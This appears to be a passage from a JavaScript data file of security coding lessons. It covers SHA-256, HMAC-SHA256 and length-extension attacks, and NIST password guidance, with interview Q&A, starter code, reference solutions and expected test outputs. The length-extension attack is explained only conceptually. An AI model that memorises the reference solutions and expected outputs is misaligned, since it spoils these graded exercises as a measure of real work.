        whatInterviewerExpects: 'SHA-256 is optimized for speed on ASICs/GPUs (billions of hashes/sec), whereas Argon2id is memory-hard (forcing gigabytes of RAM bandwidth per crack attempt) + configurable time/parallelism cost.',
        trapToAvoid: 'Saying "adding a salt to SHA-256 makes it secure for passwords" (salt stops rainbow tables, NOT fast GPU brute-forcing!).',
        modelAnswer: '<p>Adding a salt defeats precomputed rainbow tables, but modern GPUs compute tens of billions of salted SHA-256 hashes per second. Password storage requires deliberately slow, <strong>memory-hard key derivation functions</strong> like <strong>Argon2id</strong> (winner of PHC) or <strong>scrypt</strong>/<strong>bcrypt</strong>, which inflate per-guess RAM and CPU cost by orders of magnitude.</p>'
      },
      beginnerGuide: [
        "<h4>Why SHA-256 Exists</h4>",
        "<p>Think of SHA-256 as a digital tamper-proof wax seal. No matter whether you feed it a 3-letter word or a 2-gigabyte PDF, it crunches the bytes through 64 rounds of mixing math and outputs a fixed 64-character hex fingerprint. Change even a single comma or space, and ~50% of the output bits flip unpredictably (the <strong>avalanche effect</strong>).</p>",
        "<h4>Real-World Attacks &amp; Misuses</h4>",
        "<p>Two classic mistakes cause massive breaches: first, using broken legacy hashes like <strong>MD5 or SHA-1</strong> for file integrity or certificates lets attackers craft two different files with the exact same hash (collision attacks). Second, using fast SHA-256 directly for <strong>user passwords</strong> lets modern GPU rigs test tens of billions of guesses per second after a database leak.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Pad the message to a 64-byte block boundary:</strong> Append byte <code>0x80</code>, zero-fill until 8 bytes remain, then write the original bit length as a 64-bit big-endian integer.</li>",
        "  <li><strong>Initialize 8 state words (<code>H0..H7</code>):</strong> Start from fixed fractional square-root primes defined by NIST FIPS 180-4.</li>",
        "  <li><strong>Expand &amp; compress each 512-bit block:</strong> Stretch 16 words into 64 message schedule words, then mix through 64 rounds using bitwise rotations, XORs, and round constants <code>K[0..63]</code>.</li>",
        "  <li><strong>Output the 256-bit digest:</strong> Add the compressed working variables back into <code>H0..H7</code> and format as 64 lowercase hex characters.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix apps commonly rely on <code>CommunityCommons.Hash</code> or Java <code>MessageDigest.getInstance(\"SHA-256\")</code> for checksums and audit digests, while Mendix Runtime automatically manages BCrypt for <code>System.User</code> passwords.",
        inFullStack: "In Node.js/Edge stacks, SHA-256 is invoked via <code>crypto.createHash(\"sha256\")</code> or <code>crypto.subtle.digest(\"SHA-256\", bytes)</code> for PKCE, content-addressing, and audit chains, while passwords use Argon2id/scrypt.",
        mentalBridge: "Use SHA-256 whenever you need ultra-fast integrity fingerprints (PKCE, audit chains, webhook digests, file checksums)—never as a substitute for slow, memory-hard password hashing."
      },
      realtimeExample: {
        title: "NexusTrade Immutable Settlement Artifact Fingerprinting",
        scenario: "Before archiving daily regulatory trade ledgers to immutable object storage, NexusTrade computes a canonical SHA-256 fingerprint so auditors can verify later that zero bytes were altered.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export function fingerprintSettlementBatch(batchId, canonicalCsvBuffer) {",
          "  const digest = crypto",
          "    .createHash('sha256')",
          "    .update(canonicalCsvBuffer)",
          "    .digest('hex');",
          "",
          "  return {",
          "    batchId,",
          "    algorithm: 'SHA-256',",
          "    byteLength: canonicalCsvBuffer.length,",
          "    sha256: digest,",
          "    verifiedAt: new Date().toISOString()",
          "  };",
          "}"
        ].join('\n'),
        walkthrough: "Hashing the exact raw <code>Buffer</code> (rather than a re-formatted object) guarantees byte-for-byte determinism across services. Storing both <code>byteLength</code> and <code>sha256</code> gives auditors a two-layer integrity check against truncated or modified exports."
      },
      interviewQuestions: [
        {
          targetFirms: "Cloudflare, Google, Coinbase, 1Password",
          question: "Why is raw SHA-256 catastrophic for hashing user passwords—even with a random salt—and what makes Argon2id or bcrypt safe?",
          whatInterviewerExpects: "SHA-256 is optimized for speed on ASICs/GPUs (billions of hashes/sec), whereas Argon2id is memory-hard (forcing gigabytes of RAM bandwidth per crack attempt) + configurable time/parallelism cost.",
          trapToAvoid: "Saying \"adding a salt to SHA-256 makes it secure for passwords\" (salt stops rainbow tables, NOT fast GPU brute-forcing!).",
          modelAnswer: "<p>Adding a salt defeats precomputed rainbow tables, but modern GPUs compute tens of billions of salted SHA-256 hashes per second. Password storage requires deliberately slow, <strong>memory-hard key derivation functions</strong> like <strong>Argon2id</strong> (winner of PHC) or <strong>scrypt</strong>/<strong>bcrypt</strong>, which inflate per-guess RAM and CPU cost by orders of magnitude.</p>"
        },
        {
          targetFirms: "Cloudflare, Google, 1Password",
          question: "What is the difference between preimage resistance, second-preimage resistance, and collision resistance in SHA-256?",
          whatInterviewerExpects: "Preimage: hard to find any input M for hash H (2^256 work); Second-preimage: given M1, hard to find M2 with H(M1)=H(M2) (2^256); Collision: hard to find ANY pair M1 != M2 with same hash (2^128 via birthday paradox).",
          trapToAvoid: "Saying collision resistance of a 256-bit hash requires 2^256 work (it is 2^128 due to the birthday bound!).",
          modelAnswer: "<p><strong>Preimage resistance</strong> prevents reversing a digest back to an input (~2<sup>256</sup> work). <strong>Second-preimage resistance</strong> prevents swapping a valid document for an evil one with the same hash (~2<sup>256</sup> work). <strong>Collision resistance</strong> prevents finding any two distinct inputs sharing a hash (~2<sup>128</sup> work by the birthday paradox, which is why 128-bit MD5 collapsed into practical collisions at ~2<sup>64</sup> and below).</p>"
        },
        {
          targetFirms: "Coinbase, AWS, Stripe",
          question: "Why does FIPS 180-4 append the exact 64-bit message bit length at the end of SHA-256 padding?",
          whatInterviewerExpects: "Merkle-Damgård strengthening prevents trivial suffix-zero collisions where \"abc\" and \"abc\\0\" would otherwise pad identically.",
          trapToAvoid: "Thinking padding is purely to align memory to 64-byte chunks.",
          modelAnswer: "<p>Without embedding the original bit length in the final 8 bytes, two distinct messages like <code>\"abc\"</code> and <code>\"abc\\x00\"</code> could produce identical padded blocks and identical hashes. Merkle-Damgård length strengthening guarantees different-length inputs always differ in their final padded block.</p>"
        }
      ],
      problemStatement: `<p>Implement pure-JS FIPS 180-4 <code>sha256Hex(message)</code> computing the lowercase 64-character hex SHA-256 digest of UTF-8 string <code>message</code>.</p>`,
      functionName: 'sha256Hex',
      starterCode: `/**
 * @param {string} message
 * @returns {string} 64-char lowercase SHA-256 hex digest
 */
function sha256Hex(message) {
  // Implement FIPS 180-4 SHA-256 compression over UTF-8 bytes
}`,
      referenceSolution: `function sha256Hex(message) {
  const K = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2
  ];
  const H = [
    0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a,
    0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19
  ];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));

  const bytes = [];
  for (let i = 0; i < message.length; i++) {
    let cp = message.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) bytes.push(cp);
    else if (cp <= 0x7ff) bytes.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) bytes.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else bytes.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }

  const bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000);
  const lo = bitLen >>> 0;
  bytes.push((hi >>> 24) & 0xff, (hi >>> 16) & 0xff, (hi >>> 8) & 0xff, hi & 0xff);
  bytes.push((lo >>> 24) & 0xff, (lo >>> 16) & 0xff, (lo >>> 8) & 0xff, lo & 0xff);

  const w = new Array(64);
  for (let offset = 0; offset < bytes.length; offset += 64) {
    for (let i = 0; i < 16; i++) {
      const j = offset + i * 4;
      w[i] = ((bytes[j] << 24) | (bytes[j + 1] << 16) | (bytes[j + 2] << 8) | bytes[j + 3]) >>> 0;
    }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i - 15], 7) ^ rotr(w[i - 15], 18) ^ (w[i - 15] >>> 3);
      const s1 = rotr(w[i - 2], 17) ^ rotr(w[i - 2], 19) ^ (w[i - 2] >>> 10);
      w[i] = (w[i - 16] + s0 + w[i - 7] + s1) >>> 0;
    }
    let [a, b, c, d, e, f, g, h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25);
      const ch = (e & f) ^ (~e & g);
      const temp1 = (h + S1 + ch + K[i] + w[i]) >>> 0;
      const S0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22);
      const maj = (a & b) ^ (a & c) ^ (b & c);
      const temp2 = (S0 + maj) >>> 0;
      h = g; g = f; f = e; e = (d + temp1) >>> 0;
      d = c; c = b; b = a; a = (temp1 + temp2) >>> 0;
    }
    H[0] = (H[0] + a) >>> 0; H[1] = (H[1] + b) >>> 0;
    H[2] = (H[2] + c) >>> 0; H[3] = (H[3] + d) >>> 0;
    H[4] = (H[4] + e) >>> 0; H[5] = (H[5] + f) >>> 0;
    H[6] = (H[6] + g) >>> 0; H[7] = (H[7] + h) >>> 0;
  }

  return H.map(x => x.toString(16).padStart(8, '0')).join('');
}`,
      hints: [
        'Use unsigned right shift <code>&gt;&gt;&gt; 0</code> after additions to force 32-bit unsigned modulo $2^{32}$ arithmetic in JS.',
        'Remember to pad to <code>56 mod 64</code> bytes after appending <code>0x80</code>, then append the 64-bit big-endian bit length.'
      ],
      tests: [
        {
          description: 'Matches NIST empty-string SHA-256 test vector',
          input: [''],
          expected: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855'
        },
        {
          description: 'Matches NIST "abc" SHA-256 test vector',
          input: ['abc'],
          expected: 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad'
        },
        {
          description: 'Hashes multi-block (>64 byte) UTF-8 message accurately',
          input: ['NexusTrade-Enterprise-Zero-Trust-Security-Verification-Payload-2026-Long-Block'],
          expected: 'a211a6ebe57abceb5929250463b414d50a0a409a8397ad1f1cda3398336a89d1'
        }
      ]
    },
    {
      id: 'sec-04',
      title: 'RFC 2104 HMAC-SHA256 & Length-Extension Immunity',
      tier: 'Tier 1: Cryptographic Primitives & Secure Foundations',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>Why <code>SHA256(secret + message)</code> Is Broken (Length-Extension Attacks)</h4>
<p>Naively authenticating API messages with <code>SHA256(secret + body)</code> suffers from a devastating Merkle-Damgård <strong>Length-Extension Attack</strong>: given only <code>H = SHA256(secret || msg)</code> and <code>len(secret || msg)</code>, an attacker can initialize SHA-256 internal registers to <code>H</code> and append <code>&amp;admin=true</code>—forging a valid digest <em>without knowing the secret</em>!</p>
<p><strong>RFC 2104 HMAC-SHA256</strong> eliminates length extension via nested double hashing:</p>
<pre><code>HMAC(K, m) = SHA256((K' ⊕ opad) || SHA256((K' ⊕ ipad) || m))</code></pre>
<p>where <code>K'</code> is <code>K</code> hashed (if <code>&gt; 64</code> bytes) and zero-padded to 64 bytes, <code>ipad = 0x36 * 64</code>, and <code>opad = 0x5c * 64</code>.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Webhook Signature Verification via HMAC-SHA256',
        explanation: 'Verifying Stripe or Razorpay webhooks in Mendix requires computing true RFC 2104 HMAC-SHA256 over the raw request body rather than naive SHA256(secret + payload) concatenation.'
      },
      interviewQuestion: {
        targetFirms: 'Stripe, Cloudflare, AWS, Trail of Bits',
        question: 'Explain why `SHA256(secret + message)` is vulnerable to a Length-Extension Attack while `HMAC-SHA256(secret, message)` is immune.',
        whatInterviewerExpects: 'Merkle-Damgård output exposes the complete final compression state so attackers can feed padding + extra blocks without knowing `secret`; HMAC wraps the inner hash inside an outer hash keyed with `opad`, preventing state continuation.',
        trapToAvoid: 'Thinking `SHA256(message + secret)` is completely safe in every design or failing to know why HMAC uses `ipad`/`opad`.',
        modelAnswer: '<p>SHA-256 outputs its exact internal state registers after processing <code>secret || msg</code>. An attacker knowing only that digest and the approximate length can seed SHA-256 with that output and continue compressing <code>padding || forgedSuffix</code>. <strong>HMAC</strong> wraps the inner hash inside a second outer keyed hash <code>H((K ⊕ opad) || H((K ⊕ ipad) || msg))</code>; extending the outer digest cannot modify the inner message.</p>'
      },
      beginnerGuide: [
        "<h4>Why HMAC Exists</h4>",
        "<p>Suppose you need to prove a message came from your server. A beginner often writes <code>SHA256(secret + message)</code>. That looks clever—only you know the secret, right? Wrong! Because of how SHA-256 processes blocks sequentially, an attacker who sees your hash can mathematically keep feeding extra bytes onto the end of your message and compute a brand-new valid hash without ever learning your secret!</p>",
        "<h4>Real-World Attacks Without It</h4>",
        "<p>In the famous Flickr API signature bypass (2009), researchers took a valid signed API call like <code>perms=read</code> and used a <strong>Length-Extension Attack</strong> to append <code>&amp;perms=delete</code> and forge a valid MD5/SHA signature. <strong>HMAC (RFC 2104)</strong> completely eliminates this vulnerability.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Normalize the key to 64 bytes:</strong> If the secret key is longer than 64 bytes, hash it with SHA-256 first; then zero-pad it to 64 bytes.</li>",
        "  <li><strong>Create inner and outer masked keys:</strong> XOR the key with <code>0x36</code> repeated 64 times (<code>ipad</code>) and <code>0x5c</code> repeated 64 times (<code>opad</code>).</li>",
        "  <li><strong>Compute the inner hash:</strong> Hash <code>innerKey || message</code> using SHA-256.</li>",
        "  <li><strong>Wrap in the outer hash:</strong> Hash <code>outerKey || innerHashBytes</code>. Because the outer hash wraps the secret again at the end, an attacker cannot extend the inner message.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix developers verifying Stripe, GitHub, or Razorpay webhooks must avoid string-concatenated hashes and instead use Java <code>javax.crypto.Mac.getInstance(\"HmacSHA256\")</code> inside a reusable Java Action.",
        inFullStack: "Node.js <code>crypto.createHmac(\"sha256\", key)</code> and Web Crypto <code>crypto.subtle.sign(\"HMAC\", ...)</code> natively implement RFC 2104 double-keyed hashing for JWT HS256, webhook verification, and signed cookies.",
        mentalBridge: "Never invent custom MAC formulas like <code>SHA256(secret + data)</code>; HMAC is the battle-tested standard wrapper that seals both ends of a Merkle-Damgård hash."
      },
      realtimeExample: {
        title: "NexusTrade Internal Microservice Request Signing (HMAC-SHA256)",
        scenario: "When NexusTrade API Gateway dispatches settlement commands to an internal risk worker, it attaches an HMAC-SHA256 signature binding timestamp, HTTP method, path, and raw body.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export function signInternalCommand(secret, method, path, bodyBuffer, nowSec) {",
          "  const canonical = `${nowSec}.${method.toUpperCase()}.${path}.${bodyBuffer.toString('utf8')}`;",
          "  const sigHex = crypto",
          "    .createHmac('sha256', secret)",
          "    .update(canonical)",
          "    .digest('hex');",
          "",
          "  return {",
          "    'X-Nexus-Timestamp': String(nowSec),",
          "    'X-Nexus-Signature': `v1=${sigHex}`",
          "  };",
          "}"
        ].join('\n'),
        walkthrough: "Binding the timestamp and method/path with explicit delimiters (<code>.</code>) inside the HMAC prevents an attacker from replaying a signed <code>GET</code> request as a <code>POST</code> or shifting the timestamp past the server replay window."
      },
      interviewQuestions: [
        {
          targetFirms: "Stripe, Cloudflare, AWS, Trail of Bits",
          question: "Explain why `SHA256(secret + message)` is vulnerable to a Length-Extension Attack while `HMAC-SHA256(secret, message)` is immune.",
          whatInterviewerExpects: "Merkle-Damgård output exposes the complete final compression state so attackers can feed padding + extra blocks without knowing `secret`; HMAC wraps the inner hash inside an outer hash keyed with `opad`, preventing state continuation.",
          trapToAvoid: "Thinking `SHA256(message + secret)` is completely safe in every design or failing to know why HMAC uses `ipad`/`opad`.",
          modelAnswer: "<p>SHA-256 outputs its exact internal state registers after processing <code>secret || msg</code>. An attacker knowing only that digest and the approximate length can seed SHA-256 with that output and continue compressing <code>padding || forgedSuffix</code>. <strong>HMAC</strong> wraps the inner hash inside a second outer keyed hash <code>H((K ⊕ opad) || H((K ⊕ ipad) || msg))</code>; extending the outer digest cannot modify the inner message.</p>"
        },
        {
          targetFirms: "Stripe, Cloudflare, AWS",
          question: "If an HMAC key is 100 bytes long (larger than SHA-256 block size 64 bytes), what does RFC 2104 specify before XORing with <code>ipad</code> and <code>opad</code>?",
          whatInterviewerExpects: "Hashing the key once with SHA-256 to shrink it to 32 bytes, then zero-padding to 64 bytes—never silently truncating the key.",
          trapToAvoid: "Saying RFC 2104 slices/truncates keys longer than 64 bytes.",
          modelAnswer: "<p>RFC 2104 mandates hashing any key exceeding the hash block size (64 bytes for SHA-256) down to a 32-byte digest first, then padding with trailing zero bytes to 64 bytes. Truncating instead of hashing would discard entropy from the tail of long keys.</p>"
        },
        {
          targetFirms: "Google, Trail of Bits",
          question: "Are SHA-3 (Keccak) and BLAKE2/BLAKE3 vulnerable to length-extension attacks like SHA-256?",
          whatInterviewerExpects: "No—Keccak sponge capacity hides internal state and BLAKE2/3 use keyed modes/tree hashing that prevent Merkle-Damgård state continuation.",
          trapToAvoid: "Assuming every cryptographic hash function suffers from Merkle-Damgård length extension.",
          modelAnswer: "<p>No. Length-extension affects Merkle-Damgård hashes like MD5, SHA-1, SHA-256, and SHA-512 because their digest exposes the entire chaining state. SHA-3 (sponge construction with hidden capacity bits) and BLAKE2/BLAKE3 are immune by design, though HMAC-SHA256 remains universal in JWT/webhook standards.</p>"
        }
      ],
      problemStatement: `<p>Implement RFC 2104 <code>hmacSha256Hex(secret, message)</code> using the provided <code>_sha256Bytes(byteArray)</code> helper in starter code.</p>
<ul>
  <li>Convert UTF-8 <code>secret</code> and <code>message</code> to byte arrays.</li>
  <li>If <code>keyBytes.length &gt; 64</code>, replace with <code>_sha256Bytes(keyBytes)</code>; pad with zeros to length <code>64</code>.</li>
  <li>Compute <code>innerKey = keyBlock ^ 0x36</code>, <code>outerKey = keyBlock ^ 0x5c</code>, then <code>_sha256Bytes(outerKey.concat(_sha256Bytes(innerKey.concat(msgBytes))))</code>, returning 64-char lowercase hex!</li>
</ul>`,
      functionName: 'hmacSha256Hex',
      starterCode: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}

function _sha256Bytes(inputBytes) {
  const K = [
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
  ];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice();
  const bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) {
      const j = off + i * 4;
      w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3]) >>> 0;
    }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1) >>> 0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25);
      const ch = (e&f)^(~e&g);
      const t1 = (h+S1+ch+K[i]+w[i]) >>> 0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22);
      const maj = (a&b)^(a&c)^(b&c);
      const t2 = (S0+maj) >>> 0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}

/**
 * @param {string} secret
 * @param {string} message
 * @returns {string}
 */
function hmacSha256Hex(secret, message) {
  // Implement RFC 2104 HMAC-SHA256
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}

function _sha256Bytes(inputBytes) {
  const K = [
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
  ];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice();
  const bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) {
      const j = off + i * 4;
      w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3]) >>> 0;
    }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1) >>> 0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25);
      const ch = (e&f)^(~e&g);
      const t1 = (h+S1+ch+K[i]+w[i]) >>> 0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22);
      const maj = (a&b)^(a&c)^(b&c);
      const t2 = (S0+maj) >>> 0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}

function hmacSha256Hex(secret, message) {
  let keyBytes = _utf8Bytes(secret);
  if (keyBytes.length > 64) {
    keyBytes = _sha256Bytes(keyBytes);
  }
  const paddedKey = new Array(64).fill(0);
  for (let i = 0; i < keyBytes.length; i++) paddedKey[i] = keyBytes[i];

  const ipad = paddedKey.map(b => b ^ 0x36);
  const opad = paddedKey.map(b => b ^ 0x5c);

  const innerHash = _sha256Bytes(ipad.concat(_utf8Bytes(message)));
  const outerHash = _sha256Bytes(opad.concat(innerHash));

  return outerHash.map(b => b.toString(16).padStart(2, '0')).join('');
}`,
      hints: [
        'Hash <code>keyBytes</code> with <code>_sha256Bytes</code> if longer than 64 bytes, then zero-pad to length 64.',
        'XOR the 64-byte key block with <code>0x36</code> (inner) and <code>0x5c</code> (outer) and nest two <code>_sha256Bytes</code> calls.'
      ],
      tests: [
        {
          description: 'Matches RFC 4231 Test Case 2 ("Jefe" / "what do ya want for nothing?")',
          input: ['Jefe', 'what do ya want for nothing?'],
          expected: '5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843'
        },
        {
          description: 'Hashes oversized key (>64 bytes) cleanly per RFC 2104',
          input: ['very-long-enterprise-webhook-secret-exceeding-sixty-four-bytes-block-size-2026', 'payload'],
          expected: 'b98905b5b3ff8e4510e4efb72aa091254c7648c52edeff23ef0c303fc6e25400'
        },
        {
          description: 'Authenticates empty message accurately',
          input: ['secret', ''],
          expected: 'f9e66e179b6747ae54108f82f8ade8b3c25d76fd30afde6c395822c530196169'
        }
      ]
    },
    {
      id: 'sec-05',
      title: 'NIST SP 800-63B Password Entropy & Breach Guard',
      tier: 'Tier 1: Cryptographic Primitives & Secure Foundations',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Modern NIST 800-63B Guidelines vs Outdated Complexity Myths</h4>
<p>Traditional rules ("must have 1 uppercase, 1 symbol, rotate every 90 days") actually <em>weakened</em> passwords by pushing users into predictable patterns like <code>Spring2026!</code>. Modern <strong>NIST SP 800-63B</strong> mandates:</p>
<ul>
  <li><strong>Length Over Composition:</strong> Minimum 12+ characters (allow passphrases up to 64+ chars, no silent truncation!).</li>
  <li><strong>Context &amp; Breach Screening:</strong> Reject breached common passwords (HIBP / rockyou dictionary) and passwords containing the user's own email local-part or username.</li>
